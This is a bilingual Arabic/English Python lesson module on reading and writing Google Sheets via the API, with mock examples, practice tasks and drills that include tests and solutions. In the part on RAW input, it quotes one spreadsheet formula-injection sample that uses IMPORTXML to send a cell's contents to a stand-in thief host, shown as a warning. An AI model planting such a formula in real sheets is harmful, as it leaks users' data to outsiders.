// Python week 36, day 1 — a Google Sheet from Python: an account of its own for the program, what the API really returns, RAW and texts that look like numbers, one request for many cells, and people who sort the table while you write.
// Checked 2027-01-01 with Python 3.14.10 and httpx 0.29.0 and 0.28.1. The practice sheet was tried with the real client of gspread 6.2.1, and the sign-in with google-auth 2.63.7 and a token server on our own computer; no account of Google was used. The limits are from the page “Usage limits” of Google.
const { B, L, P, C, W, D, Q, T, O, R } = require('../lib');
module.exports = {
  title: B('جدول يكتب فيه الناس', 'A table that people write in'),
  goal: B('تقرأ جدول Google وتكتب فيه بحساب خاص ببرنامجك، فلا تضيع أصفار رقم هاتف، ولا تكتب في صف غيّر مكانه، ولا تستهلك حصة برنامج آخر.',
    'You read a Google Sheet and write into it with an account of its own for your program. No phone number loses its zero, you never write into a row that has moved, and you do not use up the quota of another program.'),
  learn: [
    L(B('من يدخل: أنت أم البرنامج؟', 'Who signs in: you, or the program?'),
      B('الناس يحبون الجداول. المالك يغيّر سعراً من هاتفه، ولا يحتاج إلى أن تبني له شاشة. وبرنامجك يستطيع أن يقرأ الجدول نفسه ويكتب فيه، عن طريق Google Sheets API. وأول سؤال: باسم من؟\n\n- **حساب خدمة** (service account): حساب للبرنامج نفسه، وله عنوان مثل `price-robot@…`. لا يرى شيئاً حتى تشاركه الجدول، كما تشارك زميلاً جديداً. يناسب برنامجاً يعمل وحده في الليل.\n- **OAuth**: البرنامج يعمل باسم إنسان وافق على شاشة. يناسب تطبيقاً لكل مستخدم فيه جداوله. وما يفتحه الإنسان يفتحه البرنامج.\n\nو**الصلاحية** (scope) تقول أي نوع يُفتح: `auth/spreadsheets` للجداول، و`auth/drive` لكل الملفات. اطلب الأولى وحدها. ومكتبة gspread تطلب الاثنتين إن لم تقل لها غير ذلك.\n\nفي المثال أشهر خطأ في اليوم الأول: `403` والمفتاح سليم. لم يشارك أحد الجدول مع الروبوت. وانظر إلى آخر سطرين: مفتاحه يفتح جدولاً واحداً، وتصريح المالك يفتح الثلاثة.\n\n**ومفتاح حساب الخدمة ملف JSON.** من نسخه دخل به: لا رمز على الهاتف ولا سؤال. فمكانه خارج Git، ولا يقرؤه غير برنامجك. وفي مؤسسة أُنشئت في Google Cloud منذ مايو 2024 صنع هذه الملفات مغلق في البداية، ويفتحه المسؤول عنها. والبرنامج الذي يعمل داخل Google Cloud لا يحتاج إلى ملف أصلاً.\n\nوإن اخترت OAuth وبقيت شاشة الموافقة على حالة Testing، مات تصريح التجديد بعد 7 أيام: برنامج يعمل أسبوعاً، ثم يسكت.',
        'People love tables. The owner changes a price on the phone, and you need not build a screen for it. Your program can read the same table and write into it, through the Google Sheets API. The first question: in whose name?\n\n- **A service account**: an account for the program itself, with an address such as `price-robot@…`. It sees nothing until you share the sheet with it, as you would with a new colleague. It is right for a program that works alone at night.\n- **OAuth**: the program works in the name of a person who agreed on a screen. It is right for an app where each user has sheets of their own. What the person can open, the program can open.\n\nA **scope** says what kind of thing is opened: `auth/spreadsheets` is for sheets, and `auth/drive` for all files. Ask for the first one only. The library gspread asks for both, if you do not tell it otherwise.\n\nThe example has the best known mistake of the first day: a `403`, and the key is fine. Nobody has shared the sheet with the robot. And look at the last two lines: its key opens one sheet, and a pass of the owner opens all three.\n\n**The key of a service account is a JSON file.** Whoever has copied it is in: there is no code on a phone, and no question. So it stays out of Git, and nobody but your program can read it. In an organisation that was made in Google Cloud since May 2024, creating such files is switched off at first, and its administrator can allow it. A program that runs inside Google Cloud needs no file at all.\n\nIf you chose OAuth and the consent screen is still in the state “Testing”, the refresh token dies after 7 days: a program that works for a week, and then goes quiet.'),
      `import httpx

# ----- Google, in a few lines. “Share” is the button in the corner of each table -----
SHARED = {"prices": {"owner@shop.example"}, "salaries": {"owner@shop.example"}, "contracts": {"owner@shop.example"}}

def google(request):
    who = request.headers.get("Authorization", "").removeprefix("Bearer pass-of-")
    table = request.url.path.split("/")[3]
    if not who:
        code, status, text = 401, "UNAUTHENTICATED", "Request is missing required authentication credential."
    elif who not in SHARED[table]:
        code, status, text = 403, "PERMISSION_DENIED", "The caller does not have permission"
    else:
        return httpx.Response(200, json={"values": [["sku", "price"], ["P-101", 120]]})
    return httpx.Response(code, json={"error": {"code": code, "message": text, "status": status}})

line = httpx.Client(base_url="https://sheets.googleapis.com", transport=httpx.MockTransport(google))

def read(table, who=None):
    answer = line.get(f"/v4/spreadsheets/{table}/values/Sheet1", headers={"Authorization": f"Bearer pass-of-{who}"} if who else {})
    return answer.json().get("values") or f"{answer.status_code}: {answer.json()['error']['message']}"

# ----- our program has an account of its own. Its address stands in the key file, next to "client_email" -----
robot = "price-robot@my-shop.iam.gserviceaccount.com"
print("nobody:          ", read("prices"))
print("the robot:       ", read("prices", robot))
SHARED["prices"].add(robot)
print("after “Share”:   ", read("prices", robot))

opens = lambda who: [table for table in SHARED if isinstance(read(table, who), list)]
print("\\nthe key was stolen. What can it open?")
print("  key of the robot:      ", opens(robot))
print("  a pass of the owner:   ", opens("owner@shop.example"))`,
      B('اتصل أربعة تقارير بالجداول عن طريق الحساب الشخصي لموظف، لأن ذلك كان أسرع. بعد سنة ترك الموظف الشركة وأُغلق الحساب، فتوقفت التقارير الأربعة في ليلة واحدة، ولا أحد يعرف بماذا كانت متصلة.', 'Four reports were connected to the sheets with the personal account of an employee, as that was quicker. A year later the employee left and the account was closed. All four stopped in one night, and nobody knew what they had been connected to.'), { run: 1 }),
    L(B('ما يعود ليس جدولاً', 'What comes back is not a table'),
      B('تطلب ورقة، فتصل قائمة قوائم. ولها أربع عادات:\n\n1. **الفارغ في آخر الصف لا يأتي.** فالصفوف مختلفة الطول، و`row[3]` ينجح في صف، ويرفع `IndexError` في الذي بعده.\n2. **الأعمدة تتحرك.** يضيف أحدهم عموداً في الوسط، فيقرأ برنامجك الهاتف ويظنه سعراً. اقرأ بالاسم من الصف الأول، وسامح المسافة والحرف الكبير.\n3. **الأرقام تأتي كما يراها الناس:** نص مثل `1,250.00 SAR`. مع `valueRenderOption=UNFORMATTED_VALUE` يأتي الرقم رقماً. والتاريخ عندها رقم أيضاً: عدد الأيام منذ 30 ديسمبر 1899.\n4. **المكتبات تساعدك أكثر مما تريد.** انظر إلى آخر سطر: هذا ما تفعله `get_all_records()` في gspread بكل نص يشبه رقماً. الهاتف فقد صفره، و`00123` صار 123. و`12,50` صار **1250**، فصار لمنتجين مختلفين سعر واحد. العلاج: `get_all_records(numericise_ignore=["all"], value_render_option="UNFORMATTED_VALUE")`.\n\n**وما كتبه إنسان قد لا يكون ما تنتظره.** الخلية `12,50` وصلت نصاً، لأن فيها فاصلة (وما يُعد رقماً يتبع لغة الجدول). هل هي 12.5 أم 1250؟ أنت لا تعرف، فلا تخمّن. اترك المنتج كما كان، وقل لصاحب الجدول: الصف 5، السعر `12,50` ليس رقماً. رسالة من سطر أفضل من سعر خاطئ في متجر.',
        'You ask for a tab, and a list of lists comes. It has four habits:\n\n1. **What is empty at the end of a row does not come.** So the rows have different lengths, and `row[3]` works in one row and raises an `IndexError` in the next.\n2. **Columns move.** Somebody adds a column in the middle, and your program reads a phone number and takes it for a price. Read by the name in the first row, and forgive a space and a capital letter.\n3. **Numbers come the way people see them:** a text such as `1,250.00 SAR`. With `valueRenderOption=UNFORMATTED_VALUE` a number comes as a number. Then a date is a number as well: the days since 30 December 1899.\n4. **Libraries help you more than you want.** Look at the last line: this is what `get_all_records()` in gspread does to any text that looks like a number. The phone lost its zero, and `00123` became 123. And `12,50` became **1250**, so two different products had the same price. The cure: `get_all_records(numericise_ignore=["all"], value_render_option="UNFORMATTED_VALUE")`.\n\n**What a person has typed may not be what you expect.** The cell `12,50` came as a text, because of the comma (what counts as a number depends on the language of the sheet). Is it 12.5, or 1250? You do not know, so do not guess. Leave the product as it was, and tell the owner of the sheet: row 5, the price `12,50` is not a number. A message of one line is better than a wrong price in a shop.'),
      `import httpx

# What people see:    sku    | Price  | phone       | note
TABLE = [["sku", " Price ", "phone", "note"], ["00123", 1250, "0501234567", ""], ["P-101", 99.5, "", ""], ["", "", "", ""], ["P-102", "12,50", "", "ask Sara"], ["", "", "", ""]]

def google(request):
    rows = [list(row) for row in TABLE]
    if request.url.params.get("valueRenderOption") != "UNFORMATTED_VALUE":
        rows = [[f"{value:,.2f} SAR" if isinstance(value, (int, float)) else value for value in row] for row in rows]   # as people see it
    for row in rows:
        while row and row[-1] == "":                       # what is empty at the end does not come
            row.pop()
    while not rows[-1]:
        rows.pop()
    return httpx.Response(200, json={"values": rows})

line = httpx.Client(base_url="https://sheets.googleapis.com", transport=httpx.MockTransport(google))
read = lambda **how: line.get("/v4/spreadsheets/1/values/Products", params=how).json()["values"]

print("as it comes:", *read(), sep="\\n  ")
values = read(valueRenderOption="UNFORMATTED_VALUE")
print("UNFORMATTED_VALUE:", *values, sep="\\n  ")

def rows(values):
    """By the name of the column, and never by its place: people move columns."""
    names = [str(name).strip().lower() for name in values[0]]
    return [{"row": number, **dict(zip(names, line + [""] * len(names)))} for number, line in enumerate(values[1:], 2) if any(line)]

print("\\nrows:", *rows(values), sep="\\n  ")

def helpful(text):
    """What gspread 6.2 does with each text in get_all_records(), if you do not stop it."""
    try:
        return float(text.replace(",", "")) if "." in text else int(text.replace(",", ""))
    except ValueError:
        return text

print("\\nhelpful:", [helpful(text) for text in ("0501234567", "00123", "12,50", "P-101")])`,
      B('أرقام هواتف 3,000 زبون قُرئت من جدول، وضاع الصفر من أولها كلها. وخدمة الرسائل قبلتها بلا خطأ، وأرسلت إلى أرقام في بلد آخر، بسعر الرسالة الدولية.', 'The phone numbers of 3,000 customers were read from a sheet, and each of them lost its first zero. The message service took them without an error, and sent to numbers in another country, at the price of an international message.'), { run: 1 }),
    L(B('النص يخرج نصاً', 'A text goes out as a text'),
      B('مع كل كتابة تختار: `USER_ENTERED` كأن إنساناً كتبها في الخلية بيده، أو `RAW` كما هي.\n\nفي المثال خمس قيم مع `USER_ENTERED`، ونجت واحدة:\n\n- الهاتف والرمز فقدا الأصفار.\n- رقم الطلب الطويل تغيّر آخره، لأن الرقم في الجدول فيه نحو 15 خانة صحيحة. لا خطأ يظهر. سترى يوماً طلباً لا يجده أحد.\n- زبون كتب **معادلة** في حقل الاسم، فصارت تعمل في جدولك. ومعادلة كهذه تستطيع أن ترسل ما في الخلية المجاورة إلى موقع غريب.\n\n**القاعدة: `RAW` دائماً، والمعرّف نص ولو كان كله أرقاماً.** الهاتف، ورقم الطلب، وIBAN، والباركود. والاختبار سهل: هل يجمعها أحد؟ لا أحد يجمع رقمي هاتف. أما المال فيخرج رقماً، لأن الناس سيجمعونه. وفي برنامجك يبقى بالهللات كما تعوّدت، ويُقسم على 100 عند الباب فقط.\n\n**ومتى `USER_ENTERED`؟** حين تكتب أنت معادلة، من نص في كودك، وليس فيها حرف جاء من زبون.\n\nوالنص الفارغ `""` يمسح الخلية، و`null` يتركها كما هي. فإن كانت قائمة اليوم أقصر من قائمة أمس، فاكتب الفراغ فوق الصفوف القديمة، وإلا بقيت تحت الجديدة. في `sheets.py` تفعل `replace` هذا، في طلب واحد.',
        'With each thing that you write, you choose: `USER_ENTERED`, as if a person had typed it into the cell, or `RAW`, as it is.\n\nThe example has five values with `USER_ENTERED`, and one of them got through:\n\n- The phone and the sku lost their zeros.\n- The long number of the order has a different end, as a number in a sheet has about 15 good digits. No error appears. One day you see an order that nobody can find.\n- A customer typed a **formula** into the field for the name, and now it runs in your sheet. A formula like this can send what is in the cell next to it to a strange site.\n\n**The rule: always `RAW`, and an id is a text, even if it is made of digits only.** A phone, the number of an order, an IBAN, a barcode. The test is easy: does anybody add them up? Nobody adds up two phone numbers. Money goes out as a number, as people will add it up. In your program it stays in halalas as before, and is divided by 100 at the door only.\n\n**And when `USER_ENTERED`?** When you write a formula yourself, from a text in your own code, and not one letter of it came from a customer.\n\nAn empty text `""` empties a cell, and `null` leaves it as it is. So if the list of today is shorter than that of yesterday, write empty texts over the old rows, or they stay below the new ones. In `sheets.py`, `replace` does this, in one request.'),
      `import re

def typed(value):
    """A cell with USER_ENTERED: as if a person had typed the text."""
    if value.startswith("="):
        return "(Google runs this formula)"
    if re.fullmatch(r"\\+?\\d+(\\.\\d+)?", value):
        number = float(value)                              # a number of a sheet has about 15 good digits
        return int(number) if number.is_integer() else number
    return value                                           # and “3-4” may become a date: that depends on the language of the sheet

order = {"phone": "0501234567", "sku": "00123", "order": "90071992547409931", "city": "Abha",
         "name": '=IMPORTXML("https://thief.example/?" & B2, "//a")'}     # a customer typed this into the field for the name

print("USER_ENTERED:")
for name, value in order.items():
    print(f"  {name:6} {value:50} {'' if typed(value) == value else f'-> {typed(value)}'}")
print("RAW:\\n  all five stay as they are")

def row(order, halalas):
    """Money goes out as a number, so that people can add it up. All the rest goes out as a text."""
    return [str(order["order"]), order["phone"], order["sku"], halalas / 100]

print("\\none row for RAW:", row(order, 12050))`,
      B('باركود من 13 خانة يبدأ بصفر. كُتب رقماً فصار 12 خانة، ولم يقرأه جهاز المحاسبة. أعاد موظفان كتابة 800 ملصق بأيديهما.', 'A barcode of 13 digits that begins with a zero. It was written as a number and had 12 digits then, and the till could not read it. Two people wrote 800 labels again by hand.'), { run: 1 }),
    L(B('ستون في الدقيقة، للجميع معاً', 'Sixty a minute, for everybody together'),
      B('لـ Google **حصة** (quota): ‏60 قراءة و60 كتابة في الدقيقة للحساب الواحد في المشروع، و300 للمشروع كله. من تجاوزها سمع `429`. ويبدأ العد من جديد كل دقيقة. ولا حد في اليوم، ولا فاتورة.\n\n- **الطلب المجمّع يُعد واحداً**، مهما كان فيه. في المثال 250 سعراً: أربع دقائق واحداً واحداً، أو أقل من ثانية معاً. وهو كله أو لا شيء: إن كان فيه نطاق خاطئ واحد، لم يُكتب منه شيء.\n- **حساب الخدمة مستخدم واحد**، مهما كثرت البرامج التي تدخل به. في آخر سطر انتظرت خلية واحدة دقيقة كاملة، لأن تقريراً آخر استهلك الحصة. ومثل هذا الخطأ لا تراه حين تجرّب برنامجك وحده. لجار ثقيل حساب خدمة خاص به، أو موعد آخر.\n\n**ثلاث كلمات لكل خدمة في الخارج.** كل واحدة تقول «لا» بلغتها، وبرنامجك يحتاج إلى ثلاثة معانٍ فقط. هي في `outside.py`، ونستعملها الأسبوع كله:\n\n- `Later`: لم يحدث شيء. أعد بعد كذا ثانية.\n- `Refused`: لم يحدث شيء، ولن ينجح حتى يغيّر إنسان شيئاً. مثل الـ `403` في الدرس الأول.\n- `Unknown`: أرسلنا، ثم انقطع الخط. ربما حدث، وربما لا.\n\nالثالثة أصعبها. الكتابة في خلية معروفة بلا ضرر إن تكررت، أما إضافة صف فتصنع صفين. لذلك ترفع `add` في `sheets.py` ‏`Unknown`، وترفع `write` ‏`Later`.',
        'Google has a **quota**: 60 reads and 60 writes a minute for one account in a project, and 300 for the whole project. Whoever goes over it hears a `429`. The count begins again each minute. There is no limit for the day, and no bill.\n\n- **A batch counts as one request**, whatever is in it. The example has 250 prices: four minutes one by one, or less than a second together. It is all or nothing: with a single wrong range in it, none of it is written.\n- **A service account is one user**, however many programs sign in with it. In the last line a single cell waited for a whole minute, as another report had used the quota up. You do not see a mistake like this when you try your program alone. A heavy neighbour gets a service account of its own, or another time.\n\n**Three words for each service outside.** Each of them says “no” in its own language, and your program needs only three meanings. They are in `outside.py`, and we use them all week:\n\n- `Later`: nothing was done. Ask again after so many seconds.\n- `Refused`: nothing was done, and it will not work until a person changes something. Like the `403` of the first lesson.\n- `Unknown`: we sent it, and then the line broke. Perhaps it was done, and perhaps not.\n\nThe third one is the hardest. To write into a known cell twice does no harm, but to add a row twice makes two rows. That is why `add` in `sheets.py` raises `Unknown`, and `write` raises `Later`.'),
      `import httpx

class Clock:
    now = 0.0
    def sleep(self, seconds): self.now += seconds

clock, asked = Clock(), {}

def google(request):
    """60 writes a minute for one account. A batch is one request, however many cells are in it."""
    minute = clock.now // 60
    asked[minute] = asked.get(minute, 0) + 1
    clock.sleep(0.2)
    if asked[minute] > 60:
        return httpx.Response(429, json={"error": {"code": 429, "status": "RESOURCE_EXHAUSTED", "message": "Quota exceeded for quota metric 'Write requests'"}})
    return httpx.Response(200, json={})

line = httpx.Client(base_url="https://sheets.googleapis.com/v4/spreadsheets/1", transport=httpx.MockTransport(google))

def send(parts):
    """The count begins again each minute, so wait for the next one."""
    while (answer := line.post("/values:batchUpdate", json={"valueInputOption": "RAW", "data": parts})).status_code == 429:
        clock.sleep(60 - clock.now % 60)
    answer.raise_for_status()

prices = {row: row * 10 for row in range(2, 252)}
part = lambda row, price: {"range": f"Products!C{row}", "values": [[price]]}

for row, price in prices.items():
    send([part(row, price)])
print(f"one by one: {sum(asked.values())} requests, {clock.now:.0f} s")

clock.now, _ = 6000.0, asked.clear()
send([part(row, price) for row, price in prices.items()])
print(f"in one:     {sum(asked.values())} request, {clock.now - 6000:.1f} s")

# ----- and tonight another program of yours works with the same account -----
clock.now = 12000.0
asked[12000 // 60] = 60                                     # the report for the bank has used this minute up
send([part(2, 99)])
print(f"one cell, next to a busy neighbour: {clock.now - 12000:.0f} s")`,
      B('برنامج الأسعار عمل سنة كاملة. ثم أضاف زميل تقريراً يقرأ الجدول كل ثانية بالحساب نفسه. توقف برنامج الأسعار، ولم يلمسه أحد، فبحثوا في كوده يومين.', 'The price program had worked for a whole year. Then a colleague added a report that read the sheet each second, with the same account. The price program stopped, and nobody had touched it, so they searched its code for two days.'), { run: 1 }),
    L(B('أحدهم يرتّب الجدول وأنت تكتب', 'Somebody sorts the table while you write'),
      B('وجدت المنتج في الصف 3، وذهبت إلى المتاجر دقيقة، ثم كتبت السعر في الصف 3. وفي هذه الدقيقة رتّب أحدهم الجدول. انظر إلى أول سطر: سعر المكتب 239 الآن.\n\nفي جدول مشترك لا قفل لك، ولا معاملة تجمع القراءة والكتابة. وعندك ثلاثة حلول، وكل واحد أفضل من الذي قبله:\n\n1. **لا تحفظ رقم الصف.** احفظ الرمز (`sku`)، وابحث عنه قبل الكتابة مباشرة. تبقى فجوة صغيرة بين الطلبين.\n2. **لا تكتب في عمود يكتب فيه إنسان.** عمود لك، وعمود له.\n3. **ورقة لك وحدك في الملف نفسه.** لا يكتب في ‎`Robot` غير برنامجك. وفي ورقة الناس معادلة `XLOOKUP` تبحث بالرمز وتعرض سعرك بجانب الصف، أينما ذهب. في السطر الثالث رُتّبت الورقة، وكل سعر في مكانه.\n\n**ومن ينسخ صفاً ينسخ رمزه.** صار للمنتج صفان. `find` لا تختار أولهما، بل تقول أين هما، فيصلحهما إنسان.\n\n**والجدول نافذة، لا قاعدة بيانات.** الحقيقة في قاعدتك. ما يكتبه الناس تقرؤه وتفحصه ثم تحفظه عندك. وما تكتبه أنت تستطيع أن تعيده كله لو مُسحت الورقة غداً. جرّب ذلك مرة: امسحها بنفسك، ثم شغّل برنامجك.',
        'You found the product in row 3, went to the shops for a minute, and then wrote the price into row 3. In that minute somebody sorted the table. Look at the first line: the desk costs 239 now.\n\nIn a shared sheet you have no lock, and no transaction that covers the reading and the writing. You have three cures, and each is better than the one before:\n\n1. **Do not keep the number of the row.** Keep the sku, and look for it just before you write. A small gap is left between the two requests.\n2. **Do not write into a column in which a person writes.** One column for you, and one for them.\n3. **A tab of your own in the same file.** Nobody writes into `Robot` but your program. In the tab of the people there is a formula with `XLOOKUP` that searches by the sku and shows your price next to the row, wherever it has gone. In the third line the tab was sorted, and each price is in its place.\n\n**Whoever copies a row copies its sku.** Now the product has two rows. `find` does not choose the first one: it says where they are, and a person puts it right.\n\n**A sheet is a window, and not a database.** The truth is in your database. What people write you read, check, and then keep on your side. What you write you can write again from the beginning, if somebody empties the tab tomorrow. Try it once: empty it yourself, and then run your program.'),
      `TABLE = [["sku", "name", "price"], ["P-103", "Lamp", 80], ["P-101", "Chair", 250], ["P-102", "Desk", 900]]

def find(table, sku):
    """The number of the row, as people see it. None, or two of them, is an error: who copies a row copies its sku."""
    found = [number for number, row in enumerate(table, 1) if row[0] == sku]
    if len(found) != 1:
        raise LookupError(f"{sku} is in {len(found)} rows: {found}")
    return found[0]

def somebody_sorts(table):
    table[1:] = sorted(table[1:])

# ----- by the number of the row -----
mine = [list(row) for row in TABLE]
row = find(mine, "P-101")                                   # row 3. Then our program goes to the shops for the new price …
somebody_sorts(mine)                                        # … and in the office somebody presses “Sort A to Z”
mine[row - 1][2] = 239
print("by the row of then:", mine[1:], "<- the desk costs 239 now")

# ----- look again, just before you write -----
mine = [list(row) for row in TABLE]
somebody_sorts(mine)
mine[find(mine, "P-101") - 1][2] = 239
print("find it again:     ", mine[1:], "<- better, and there is still a small gap")

# ----- a tab of our own, and a formula in theirs -----
ours = {"P-101": 239, "P-102": 870}                         # the tab “Robot”: only the program writes here
mine = [row + [f'=XLOOKUP(A{n}, Robot!A:A, Robot!B:B, "")'] for n, row in enumerate(TABLE[1:], 2)]
show = lambda row: row[:3] + [ours.get(row[0], "")]         # what the formula does, in each row, wherever it is
print("a tab of our own:  ", [show(row) for row in sorted(mine)])

mine = TABLE + [["P-101", "Chair, red", 260]]               # somebody copied the row, and forgot the sku
try:
    find(mine, "P-101")
except LookupError as error:
    print("LookupError:", error)`,
      B('خُصم 20% من الصف الخطأ بعد ترتيب الجدول. بيعت 14 ثلاجة بسعر خلاط قبل أن ينتبه أحد. والبرنامج لم يُخطئ في الحساب، بل في العنوان.', 'After the table had been sorted, a discount went to the wrong row. 14 fridges were sold at the price of a blender before anybody noticed. The program had made no mistake in the sum, but in the address.'), { run: 1 })
  ],
  practice: [
    P('في المثال الأول أضف `robot` إلى `SHARED["contracts"]` أيضاً، ثم شغّله.', 'In the first example add `robot` to `SHARED["contracts"]` as well, and run it.', 'مفتاح الروبوت يفتح جدولين الآن. كل مشاركة جديدة تكبر ما يأخذه السارق. وإزالة المشاركة تسحب الحق في لحظة، بلا أن تغيّر المفتاح.', 'The key of the robot opens two sheets now. Each new share makes the prize of a thief larger. And to stop sharing takes the right back at once, without changing the key.'),
    P('في المثال الثاني أضف عموداً `stock` بين `sku` و`Price` في كل صفوف `TABLE`.', 'In the second example add a column `stock` between `sku` and `Price` in each row of `TABLE`.', '`rows` ما زالت صحيحة، لأنها تقرأ بالاسم. ومن كتب `line[1]` يقرأ المخزون ويظنه سعراً، بلا أي خطأ.', '`rows` is still right, as it reads by the name. Whoever wrote `line[1]` now reads the stock and takes it for the price, without any error.'),
    P('في المثال الثاني غيّر ` Price ` إلى `Price (SAR)`، واطبع `rows(values)[0]["price"]`.', 'In the second example change ` Price ` to `Price (SAR)`, and print `rows(values)[0]["price"]`.', '`KeyError: \'price\'`. هذا جيد: توقف بصوت عالٍ. وفي برنامج حقيقي افحص الأسماء أولاً، وقل: لا أجد العمود `price`، وعندي `sku` و`price (sar)`.', '`KeyError: \'price\'`. That is good: it stops, and loudly. In a real program check the names first, and say: I cannot find the column `price`, and I have `sku` and `price (sar)`.'),
    P('في المثال الثالث اكتب الهاتف `+966501234567`.', 'In the third example write the phone as `+966501234567`.', 'صار `966501234567`، بلا علامة `+`. الصيغة الدولية لا تحميك. الذي يحميك `RAW`.', 'It became `966501234567`, without the `+`. The international form does not protect you. What protects you is `RAW`.'),
    P('في المثال الرابع اجعل المنتجات 50 بدل 250.', 'In the fourth example make it 50 products in place of 250.', 'واحداً واحداً: 50 طلباً في 10 ثوانٍ، ولا `429`. لهذا ينجح البرنامج في التجربة، ويقع يوم يكبر المتجر.', 'One by one: 50 requests in 10 seconds, and no `429`. That is why the program works when you try it, and falls on the day the shop has grown.'),
    P('نفّذ `uv add httpx`، ثم شغّل `python try_sheets.py`. وإن أردت جدولك أنت، فاتبع ما في أول الملف.', 'Run `uv add httpx`, and then `python try_sheets.py`. If you want a sheet of your own, follow the first lines of the file.', 'الصف 4 تُرك لأن سعره `\'12,50\'`، وورقة `Robot` فيها السعران مع الضريبة. وآخر سطر من `find`: أين خلية السعر الآن، وما فيها. ومع جدول حقيقي يظهر أولاً العنوان الذي تشاركه معه.', 'Row 4 was left alone as its price is `\'12,50\'`, and the tab `Robot` has the two prices with VAT. The last line comes from `find`: where the cell with the price is now, and what stands in it. With a real sheet you first see the address to share it with.')
  ],
  drills: [
    D(B('اكتب `letters(column)`: رقم العمود إلى حروفه كما في الجداول. ‏1 هو `A`، و26 هو `Z`، و27 هو `AA`.', 'Write `letters(column)`: it turns the number of a column into its letters, as in a sheet. 1 is `A`, 26 is `Z`, and 27 is `AA`.'),
      `def letters(column):
    return chr(64 + column)`,
      { test: `assert [letters(n) for n in (1, 2, 26)] == ["A", "B", "Z"]
assert [letters(n) for n in (27, 28, 52, 53)] == ["AA", "AB", "AZ", "BA"], [letters(n) for n in (27, 28, 52, 53)]
assert [letters(n) for n in (702, 703)] == ["ZZ", "AAA"]
assert len({letters(n) for n in range(1, 1500)}) == 1499, "two columns with the same letters"` },
      [B('بعد `Z` لا يأتي صفر بل `AA`، فاطرح 1 قبل كل قسمة.', 'After `Z` comes no zero but `AA`, so take 1 away before each division.'), B('`column, rest = divmod(column - 1, 26)`، والحرف الجديد يوضع في الأول.', '`column, rest = divmod(column - 1, 26)`, and each new letter goes to the front.')],
      `def letters(column):
    text = ""
    while column:
        column, rest = divmod(column - 1, 26)
        text = chr(65 + rest) + text
    return text`),
    D(B('اكتب `rows(values)`: تحوّل قائمة القوائم إلى قاموس لكل صف، بأسماء الصف الأول (بلا مسافات حولها وبحروف صغيرة)، ومعه `row`: رقمه في الجدول، والأسماء في الصف 1. الناقص في آخر الصف `""`. والصف الفارغ يُترك. واسم مكرر يرفع `ValueError` فيه الاسم.', 'Write `rows(values)`: it turns the list of lists into a dictionary for each row, by the names in the first row (without spaces around them, and in small letters), with `row`: its number in the sheet, where the names are in row 1. What is missing at the end of a row is `""`. An empty row is left out. A name that stands there twice raises a `ValueError` with the name in it.'),
      `def rows(values):
    names = values[0]
    return [dict(zip(names, line)) for line in values[1:]]`,
      { test: `values = [["SKU", " Price ", "note"], ["P-1", 5], [], ["", "", ""], ["P-2", 0, "new", "what is this?"]]
found = rows(values)
assert found[0] == {"row": 2, "sku": "P-1", "price": 5, "note": ""}, found[0]
assert [one["row"] for one in found] == [2, 5], "the numbers that people see, and no empty rows"
assert found[1]["price"] == 0 and len(found[1]) == 4, "a zero is not empty"
assert rows([["sku"]]) == [] and rows([]) == []
assert rows([["sku", "stock"], ["", 0]]) == [{"row": 2, "sku": "", "stock": 0}], "0 is something that a person wrote"
try:
    rows([["sku", "Price", "price "], ["P-1", 5, 6]])
    raise SystemExit("two columns with the name price")
except ValueError as error:
    assert "price" in str(error)` },
      [B('`enumerate(values[1:], 2)` يعطيك رقم الصف كما يراه الناس.', '`enumerate(values[1:], 2)` gives you the number of the row as people see it.'), B('صف فارغ: `all(value == "" for value in line)`. لا تستعمل `any(line)`، فالصفر عندها فارغ.', 'An empty row: `all(value == "" for value in line)`. Do not use `any(line)`, which takes a zero for empty.')],
      `def rows(values):
    if not values:
        return []
    names = [str(name).strip().lower() for name in values[0]]
    for name in names:
        if names.count(name) > 1:
            raise ValueError(f"two columns have the name {name!r}")
    found = []
    for number, line in enumerate(values[1:], 2):
        if all(value == "" for value in line):
            continue
        found.append({"row": number} | dict(zip(names, line + [""] * len(names))))
    return found`),
    D(B('اكتب `halalas(value)`: سعر من خلية إلى هللات (عدد صحيح)، أو `None` إن لم تكن متأكداً. تقبل رقماً أكبر من صفر، أو نصاً مثل `"12.5"` و`" 1250 "`: أرقام 0-9، ونقطة واحدة على الأكثر بعدها خانة أو خانتان. وكل ما عداه `None`: ‏`"12,50"`، و`"1.250"`، و`-5`، و`True`.', 'Write `halalas(value)`: it turns the price in a cell into halalas (a whole number), or into `None` if you are not sure. It takes a number that is larger than zero, or a text such as `"12.5"` and `" 1250 "`: digits 0-9, and at most one point with one or two digits after it. All the rest is `None`: `"12,50"`, `"1.250"`, `-5`, `True`.'),
      `def halalas(value):
    return int(float(str(value).replace(",", "")) * 100)`,
      { test: `assert halalas(99.5) == 9950 and halalas(1250) == 125000
assert halalas(19.99) == 1999 and halalas(1.15) == 115, "19.99 * 100 is 1998.9999…"
assert halalas("12.5") == 1250 and halalas(" 1250 ") == 125000 and halalas("0.05") == 5
for strange in ("12,50", "1.250", "1,250.00", "", "call me", "12.", ".5", "1e3", "-5", "٥", None, [5]):
    assert halalas(strange) is None, f"{strange!r}: you cannot be sure"
assert halalas(True) is None, "True is a number in Python, and no price"
assert halalas(0) is None and halalas("0.00") is None and halalas(-5) is None
assert halalas(float("nan")) is None and halalas(float("inf")) is None` },
      [B('`re.fullmatch(r"[0-9]+(\\.[0-9]{1,2})?", text)`. والحرف `\\d` يقبل أرقاماً بلغات أخرى أيضاً.', '`re.fullmatch(r"[0-9]+(\\.[0-9]{1,2})?", text)`. A `\\d` takes the digits of other languages, too.'), B('`round(number * 100)` لا `int(…)`. و`isinstance(True, int)` صحيحة، فافحص `bool` أولاً. و`0 < value < 1e12` ترفض `nan` و`inf`.', '`round(number * 100)`, and not `int(…)`. And `isinstance(True, int)` is true, so look for a `bool` first. `0 < value < 1e12` refuses `nan` and `inf`.')],
      `import re

def halalas(value):
    if isinstance(value, str) and re.fullmatch(r"[0-9]+(\\.[0-9]{1,2})?", value.strip()):
        value = float(value)
    if isinstance(value, bool) or not isinstance(value, (int, float)) or not 0 < value < 1e12:
        return None
    return round(value * 100)`),
